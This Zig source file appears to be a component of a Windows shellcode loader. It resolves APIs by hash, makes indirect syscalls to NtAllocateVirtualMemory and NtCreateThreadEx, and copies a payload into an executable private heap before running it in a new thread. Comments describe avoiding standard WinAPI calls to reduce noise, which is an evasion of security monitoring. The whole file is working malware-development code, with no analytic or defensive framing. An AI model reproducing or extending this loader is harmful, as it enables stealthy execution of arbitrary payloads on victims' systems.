const std = @import("std");
const common = @import("../common.zig");
const hash = @import("../api/resolver.zig");
const defs = @import("../api/definitions.zig");
const syscalls = @import("syscalls.zig");
const dbg = common.dbg;

pub inline fn allocateMemoryNt(size: usize) ?*anyopaque {
    var addr: ?*anyopaque = null;
    var region_size: usize = size;
    
    // Sử dụng cơ chế Universal callSyscall
    const status = syscalls.callSyscall(hash.H_NTDLL, hash.H_NTALLOCATEVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF), // Current process handle
        &addr,
        @as(usize, 0),
        &region_size,
        defs.MEM_COMMIT | defs.MEM_RESERVE,
        defs.PAGE_READWRITE,
    });

    if (status != 0) {
        dbg("NtAllocateVirtualMemory failed with status 0x{X}", .{status});
        return null;
    }
    return addr;
}

pub inline fn executeViaHeap(payload: []const u8) void {
    dbg("Attempting Heap-based execution (payload len: {d})", .{payload.len});
    
    // Resolve APIs for Heap management (thường không qua syscall để tránh ồn ào không cần thiết)
    const pHC: defs.H_CREATE = @ptrCast(hash.resolveAPI(hash.H_KERNEL32, hash.H_HEAPCREATE) orelse return);
    const pHA: defs.H_ALLOC = @ptrCast(hash.resolveAPI(hash.H_KERNEL32, hash.H_HEAPALLOC) orelse return);
    const pHD: defs.H_DESTROY = @ptrCast(hash.resolveAPI(hash.H_KERNEL32, hash.H_HEAPDESTROY) orelse return);

    const hHeap = pHC(defs.HEAP_CREATE_ENABLE_EXECUTE, 0, 0) orelse {
        dbg("HeapCreate failed", .{});
        return;
    };

    const pMem = pHA(hHeap, 0, payload.len) orelse {
        dbg("HeapAlloc failed", .{});
        _ = pHD(hHeap);
        return;
    };

    const dest = @as([*]u8, @ptrCast(pMem))[0..payload.len];
    @memcpy(dest, payload);

    // Sử dụng NtCreateThreadEx qua Indirect Syscall thay vì CreateThread WinAPI
    var hThread: ?std.os.windows.HANDLE = null;
    const status = syscalls.callSyscall(hash.H_NTDLL, hash.H_NTCREATETHREADEX, .{
        &hThread,
        @as(u32, 0x1FFFFF), // THREAD_ALL_ACCESS
        @as(?*anyopaque, null),
        @as(std.os.windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF)),
        pMem,
        @as(?*anyopaque, null),
        @as(u32, 0),
        @as(usize, 0),
        @as(usize, 0),
        @as(usize, 0),
        @as(?*anyopaque, null),
    });

    if (status == 0 and hThread != null) {
        dbg("Thread created via NtCreateThreadEx (Indirect), waiting...", .{});
        const pWF: defs.W_OBJECT = @ptrCast(hash.resolveAPI(hash.H_KERNEL32, hash.H_WAITFORSINGLEOBJECT) orelse return);
        const pCH: defs.C_HANDLE = @ptrCast(hash.resolveAPI(hash.H_KERNEL32, hash.H_CLOSEHANDLE) orelse return);
        _ = pWF(hThread.?, 0xFFFFFFFF);
        _ = pCH(hThread.?);
    } else {
        dbg("NtCreateThreadEx failed with status 0x{X}", .{status});
    }

    dbg("Destroying private heap...", .{});
    _ = pHD(hHeap);
}
